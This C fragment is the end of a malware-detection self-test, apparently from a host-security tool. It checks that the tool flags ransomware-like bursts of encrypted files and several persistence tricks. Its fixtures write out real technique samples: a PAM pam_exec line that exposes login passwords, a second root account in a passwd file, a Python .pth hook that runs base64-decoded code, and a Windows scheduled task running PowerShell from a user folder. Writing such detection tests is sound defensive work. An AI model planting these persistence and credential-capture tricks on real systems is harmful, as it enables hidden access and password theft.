    avt_make("burst", 60); avt_scramble("burst", 60, 0); snprintf(dp, sizeof dp, "%s", avt_path("burst")); av_run_op("changes", dp, NULL, NULL, 30, out, cap); avt("burst of encrypted files", strstr(out, "STRONG SIGN") || strstr(out, "burst 2")); avt_make("work", 60); snprintf(dp, sizeof dp, "%s", avt_path("work")); avt("burst of common files gives no alarm", av_run_op("changes", dp, NULL, NULL, 30, out, cap) == 0 && !strstr(out, "STRONG SIGN"));
#endif
    avt("prevention report", av_run_op("harden", NULL, NULL, NULL, 0, out, cap) == 0 && strstr(out, "Prevention report") && strstr(out, "two-factor"));
    /* lugares novos da persistencia, no disco de mentira, e um Windows montado */
    { static const char *const N[] = {"root/etc/pam.d", "root/usr", "root/usr/lib", "root/usr/lib/python3", "root/usr/lib/python3/dist-packages", "root/Windows", "root/Windows/System32", "root/Windows/System32/Tasks"}; for (int i = 0; i < 8; i++) mkdir(avt_path(N[i]), 0755); }
    s = "auth optional pam_exec.so expose_authtok /opt/x/log.sh\n"; avt_write("root/etc/pam.d/sshd", s, strlen(s)); s = "root:x:0:0::/root:/bin/bash\nsys2:x:0:0::/:/bin/bash\nana:x:1000:1000::/home/ana:/bin/bash\n"; avt_write("root/etc/passwd", s, strlen(s)); s = "import base64;exec(base64.b64decode('eA=='))\n"; avt_write("root/usr/lib/python3/dist-packages/zz.pth", s, strlen(s)); s = "<Task><Actions><Exec><Command>powershell.exe</Command><Arguments>-File C:\\Users\\ana\\AppData\\x.ps1</Arguments></Exec></Actions></Task>"; avt_write("root/Windows/System32/Tasks/Upd", s, strlen(s));
    { char rp[600]; snprintf(rp, sizeof rp, "%s", avt_path("root")); av_run_op("persistence", rp, NULL, NULL, 1, out, cap); }
    avt("login that hands over the password", strstr(out, "login-runs-program") != NULL); avt("second root", strstr(out, "second-root") && strstr(out, "sys2") && !strstr(out, "user ana")); avt("python startup hook", strstr(out, "python-startup") != NULL); avt("task of a mounted Windows", strstr(out, "windows task") && strstr(out, "runs-from-user-folder"));
    avt("small output keeps the warning", av_run_op("rules", NULL, NULL, NULL, 0, out, 2400) == 0 && strlen(out) < 2400);
    g_av_answer = -1; free(out); free(b); free(c); avt_rm(g_avt_dir); if (sv) { setenv("KATANA_MALWARE_DIR", sv, 1); free(sv); } else unsetenv("KATANA_MALWARE_DIR");
    printf("malware selftest: %d checks, %d failures\n", g_avt_n, g_avt_f); return g_avt_f != 0;
}
